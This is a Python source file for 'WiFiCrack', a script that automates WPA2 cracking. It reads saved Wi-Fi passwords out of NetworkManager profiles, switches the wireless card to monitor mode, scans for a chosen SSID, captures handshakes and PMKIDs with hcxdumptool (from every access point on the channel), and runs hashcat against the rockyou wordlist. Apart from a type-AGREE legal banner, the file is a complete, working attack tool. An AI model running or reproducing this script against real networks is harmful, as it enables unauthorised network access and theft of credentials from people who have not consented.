
import argparse
import glob
import os
import re
import signal
import subprocess
import sys
import tempfile
import time
import configparser
import shutil


# ──────────────────────────── COLORS ────────────────────────────
class C:
    G = '\033[92m'   # green
    R = '\033[91m'   # red
    Y = '\033[93m'   # yellow
    B = '\033[94m'   # blue
    W = '\033[0m'    # reset
    BOLD = '\033[1m'


def check_root():
    """Check if script is run as root."""
    if os.geteuid() != 0:
        fail("This script must be run as root.")
        sys.exit(1)


def info(msg):
    print(f"{C.B}[*]{C.W} {msg}")

def success(msg):
    print(f"{C.G}[+]{C.W} {msg}")

def warn(msg):
    print(f"{C.Y}[!]{C.W} {msg}")

def fail(msg):
    print(f"{C.R}[-]{C.W} {msg}")


def get_saved_password(ssid):
    """
    Tries to retrieve a saved Wi-Fi password from NetworkManager profiles.
    Returns the password string or None.
    """
    info(f"Checking for saved password for '{ssid}'...")
    nm_path = '/etc/NetworkManager/system-connections/'

    try:
        connection_files = os.listdir(nm_path)
    except (FileNotFoundError, PermissionError):
        warn("Could not access NetworkManager profiles. Skipping check.")
        return None

    for filename in connection_files:
        if not filename.endswith('.nmconnection'):
            continue
            
        filepath = os.path.join(nm_path, filename)
        config = configparser.ConfigParser()
        try:
            config.read(filepath)
            
            if 'connection' in config and config.get('connection', 'id') == ssid:
                 if 'wifi-security' in config and 'psk' in config['wifi-security']:
                    password = config.get('wifi-security', 'psk')
                    success(f"Found saved password for '{ssid}'!")
                    return password

        except Exception:
            continue
            
    info("No saved password found for this network.")
    return None


# ──────────────────────────── CLEANUP HANDLER ────────────────────────────
original_iface = None
mon_iface = None
temp_dir = None

def cleanup(signum=None, frame=None):
    """Restore interface to managed mode on exit."""
    global mon_iface, original_iface, temp_dir
    print()
    info("Cleaning up...")

    if mon_iface:
        subprocess.run(['airmon-ng', 'stop', mon_iface],
                       capture_output=True, timeout=10)

    if temp_dir and os.path.exists(temp_dir):
        shutil.rmtree(temp_dir)

    # restart network manager
    subprocess.run(['systemctl', 'start', 'NetworkManager'],
                   capture_output=True, timeout=10)
    subprocess.run(['systemctl', 'start', 'wpa_supplicant'],
                   capture_output=True, timeout=10)

    success("Interface restored. Network services restarted.")
    sys.exit(0)

signal.signal(signal.SIGINT, cleanup)
signal.signal(signal.SIGTERM, cleanup)


# ──────────────────────────── DEPENDENCY CHECK ────────────────────────────
def check_deps():
    """Check for required external tools."""
    required = ['airmon-ng', 'airodump-ng', 'aireplay-ng', 'aircrack-ng', 'hashcat', 'hcxpcapngtool', 'hcxdumptool']
    missing = [tool for tool in required if not shutil.which(tool)]

    if missing:
        fail(f"Missing required tools: {', '.join(missing)}")
        # User is on Arch, suggest pacman
        if shutil.which('pacman'):
             print("    Please install the missing dependencies. On Arch Linux, you can use:")
             print("    sudo pacman -S --noconfirm aircrack-ng hashcat hcxtools hcxdumptool")
        else: # Fallback for other systems
             print("    Please install the missing dependencies. On Debian/Ubuntu, you can use:")
             print("    sudo apt update && sudo apt install -y aircrack-ng hashcat hcxtools hcxdumptool")
        sys.exit(1)
    success("All dependencies found.")


# ──────────────────────────── DETECT INTERFACE ────────────────────────────
def detect_interface():
    """Parse 'iw dev' output for a usable wireless interface."""
    result = subprocess.run(['iw', 'dev'], capture_output=True, text=True)
    interfaces = []

    for line in result.stdout.splitlines():
        stripped = line.strip()
        if stripped.startswith('Interface'):
            iface = stripped.split()[1]
            if 'p2p' not in iface.lower() and 'mon' not in iface.lower():
                interfaces.append(iface)

    if not interfaces:
        fail("No wireless interface found.")
        print("    Run: iw dev")
        sys.exit(1)

    return interfaces[0]


# ──────────────────────────── MONITOR MODE ────────────────────────────
def start_monitor(interface):
    """Kill interfering processes and start monitor mode."""
    global mon_iface

    info("Killing interfering processes...")
    subprocess.run(['airmon-ng', 'check', 'kill'],
                   capture_output=True, timeout=15)
    time.sleep(1)

    info(f"Starting monitor mode on {interface}...")
    result = subprocess.run(['airmon-ng', 'start', interface],
                            capture_output=True, text=True, timeout=15)

    iw_out = subprocess.run(['iw', 'dev'], capture_output=True, text=True)

    candidate = interface + 'mon'
    if candidate in iw_out.stdout:
        mon_iface = candidate
        success(f"Monitor interface: {mon_iface}")
        return mon_iface

    for block in iw_out.stdout.split('Interface'):
        if interface in block and 'monitor' in block:
            mon_iface = interface
            success(f"Monitor interface: {mon_iface} (same name, monitor mode)")
            return mon_iface

    for line in iw_out.stdout.splitlines():
        stripped = line.strip()
        if stripped.startswith('Interface') and 'mon' in stripped:
            mon_iface = stripped.split()[1]
            success(f"Monitor interface: {mon_iface}")
            return mon_iface

    fail("Could not start monitor mode.")
    print(f"    airmon-ng output:\n{result.stdout}\n{result.stderr}")
    cleanup()
    sys.exit(1)


# ──────────────────────────── SCAN FOR TARGET ────────────────────────────
def scan_for_target(mon_interface, target_ssid, temp_dir, timeout=60):
    """
    Run airodump-ng, parse its CSV output, return target AP info.
    Updated for better 5GHz handling.
    Returns dict: {bssid, channel, ssid, encryption} or None
    """
    csv_prefix = os.path.join(temp_dir, 'wfcrk_scan')

    info(f"Scanning for '{target_ssid}' on 5GHz band... (up to {timeout}s)")

    proc = subprocess.Popen(
        [
            'airodump-ng',
            '--write', csv_prefix,
            '--output-format', 'csv',
            '--write-interval', '2',
            '--band', 'a', # MODIFICATION: Scan only 5GHz ('a') band for efficiency
            mon_interface
        ],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL
    )

    start_time = time.time()
    target = None

    while time.time() - start_time < timeout:
        time.sleep(4)

        csv_file = csv_prefix + '-01.csv'
        if not os.path.exists(csv_file):
            continue

        try:
            with open(csv_file, 'r', errors='ignore') as f:
                raw = f.readlines()
        except IOError:
            continue

        in_ap_block = False
        for line in raw:
            stripped = line.strip()

            if stripped.startswith('BSSID') and 'ESSID' in stripped:
                in_ap_block = True
                continue

            if stripped == '' or stripped.startswith('Station MAC'):
                in_ap_block = False
                continue

            if not in_ap_block:
                continue

            parts = [p.strip() for p in line.split(',')]
            # MODIFICATION: Added a check for valid BSSID length to prevent parsing errors
            if len(parts) < 14 or len(parts[0]) != 17:
                continue

            bssid   = parts[0].strip()
            channel = parts[3].strip()
            encrypt = parts[5].strip()
            ssid    = parts[13].strip()

            if ssid == target_ssid:
                try:
                    ch = int(channel)
                except ValueError:
                    ch = -1

                target = {
                    'bssid': bssid,
                    'channel': ch,
                    'ssid': ssid,
                    'encryption': encrypt
                }
                success(f"Target found! BSSID: {bssid}, Channel: {channel}")
                break

        if target:
            break

    proc.terminate()
    try:
        proc.wait(timeout=5)
    except subprocess.TimeoutExpired:
        proc.kill()

    return target


# ──────────────────────────── LOCK CHANNEL ────────────────────────────
def lock_channel(mon_interface, channel):
    """Set monitor interface to specific channel."""
    info(f"Locking to channel {channel}...")
    subprocess.run(['iwconfig', mon_interface, 'channel', str(channel)],
                   capture_output=True)
    time.sleep(0.5)


# ──────────────────────────── CAPTURE HANDSHAKE ────────────────────────────
def capture_handshake(mon_interface, bssid, channel, temp_dir, timeout=120):
    """
    Run hcxdumptool to capture handshakes/PMKIDs.
    Returns path to .pcapng file if successful, else None.
    """
    pcapng_path = os.path.join(temp_dir, 'wfcrk.pcapng')
    info(f"Starting hcxdumptool on {mon_interface} (up to {timeout}s)...")
    warn("Capturing from all APs on the channel due to a tool issue on this system.")

    # For hcxdumptool, we need to specify the band for the channel.
    # The scan was on 5GHz, which corresponds to band 'b' for hcxdumptool.
    channel_with_band = f"{channel}b"
    info(f"Using channel {channel_with_band} for hcxdumptool.")

    cmd = [
        'hcxdumptool',
        '-i', mon_interface,
        '-w', pcapng_path,
        '-c', channel_with_band
    ]
    info(f"Running command: {' '.join(cmd)}")

    try:
        # We run with a timeout. hcxdumptool will be terminated after the timeout.
        proc = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
        info("hcxdumptool finished.")
        # Print output for debugging
        if proc.stdout:
            print("--- hcxdumptool stdout ---")
            print(proc.stdout)
        if proc.stderr:
            print("--- hcxdumptool stderr ---")
            print(proc.stderr)

    except subprocess.TimeoutExpired:
        info("hcxdumptool capture timed out as expected.")
        # This is normal, we just need to check if the file was created.

    if not os.path.exists(pcapng_path) or os.path.getsize(pcapng_path) == 0:
        warn("hcxdumptool did not create a capture file or the file is empty.")
        return None

    success(f"Capture file created: {pcapng_path}")
    return pcapng_path


# ──────────────────────────── CONVERT CAP TO HASHCAT ────────────────────────────
def convert_to_hashcat(cap_path, temp_dir):
    """Converts a .cap file to the hc22000 hashcat format."""
    hc22000_path = os.path.join(temp_dir, 'wfcrk.hc22000')
    info(f"Converting {cap_path} to hashcat format (hc22000)...")

    if not shutil.which('hcxpcapngtool'):
        fail("`hcxpcapngtool` not found. Please install `hcxtools`.")
        return None

    info("Using hcxpcapngtool...")
    result = subprocess.run([
        'hcxpcapngtool',
        '-o', hc22000_path,
        cap_path
    ], capture_output=True, text=True, timeout=30)

    # Check for successful conversion
    if result.returncode != 0 or not os.path.exists(hc22000_path) or os.path.getsize(hc22000_path) == 0:
        fail("Conversion with hcxpcapngtool failed. No valid handshake/PMKID found.")
        if result.stdout:
            info(f"hcxpcapngtool stdout:\n{result.stdout.strip()}")
        if result.stderr:
            warn(f"hcxpcapngtool stderr:\n{result.stderr.strip()}")
        return None

    success(f"Successfully converted to hashcat format: {hc22000_path}")
    return hc22000_path


# ──────────────────────────── CRACK WITH HASHCAT ────────────────────────────
def crack_password(hash_file, wordlist='/usr/share/wordlists/rockyou.txt'):
    
    if not os.path.exists(wordlist):
        warn("Rockyou missing. Download or specify --wordlist")
        return None
    
    info("Running hashcat...")
    cmd = [
        'hashcat', '-m', '22000', hash_file, wordlist,
        '-w', '3'
    ]
    
    result = subprocess.run(cmd, capture_output=True, timeout=300)
    
    if result.returncode == 0:
        success("Check ~/.hashcat/hashcat.potfile for password!")
        return True
    warn("Crack failed/not found in wordlist.")
    return False


def main():
    """Main function to run the WiFi cracking process."""
    global temp_dir
    print("\\n" + "="*60)
    print(f"{C.R} ⚠️  WiFiCrack - WPA2 Testing Tool ⚠️ {C.W}")
    print(f"{C.Y}LEGAL USE ONLY:{C.W}")
    print(f"  • Authorized pentesting")
    print(f"  • Your own networks")
    print(f"  • CTF/educational")
    print(f"{C.R}Unauthorized use = CRIME. Proceed responsibly.{C.W}")
    print("="*60 + "\\n")

    agreement = input(f"{C.Y}Type 'AGREE' to continue: ").strip().upper()
    if agreement != 'AGREE':
        sys.exit(0)

    check_root()

    parser = argparse.ArgumentParser(description='Complete WPA2 cracker')
    parser.add_argument('--ssid', '-s', required=True)
    parser.add_argument('--wordlist', '-w', default='/usr/share/wordlists/rockyou.txt')
    args = parser.parse_args()

    # Check for saved password first
    saved_password = get_saved_password(args.ssid)
    if saved_password:
        print("="*60)
        success(f"Password for '{args.ssid}': {C.G}{C.BOLD}{saved_password}{C.W}")
        print("="*60)
        sys.exit(0)
    
    info("Proceeding to capture and crack...")
    temp_dir = tempfile.mkdtemp(prefix='wfcrk-')
    check_deps()
    iface = detect_interface()
    mon_iface = start_monitor(iface)

    target = scan_for_target(mon_iface, args.ssid, temp_dir)
    if not target:
        warn("Target not found.")
        cleanup()
        sys.exit(1)

    cap = capture_handshake(mon_iface, target['bssid'], target['channel'], temp_dir)
    if cap:
        hash_file = convert_to_hashcat(cap, temp_dir)
        if hash_file:
            crack_password(hash_file, args.wordlist)
    else:
        warn("No handshake captured.")

    cleanup()


if __name__ == '__main__':
    main()
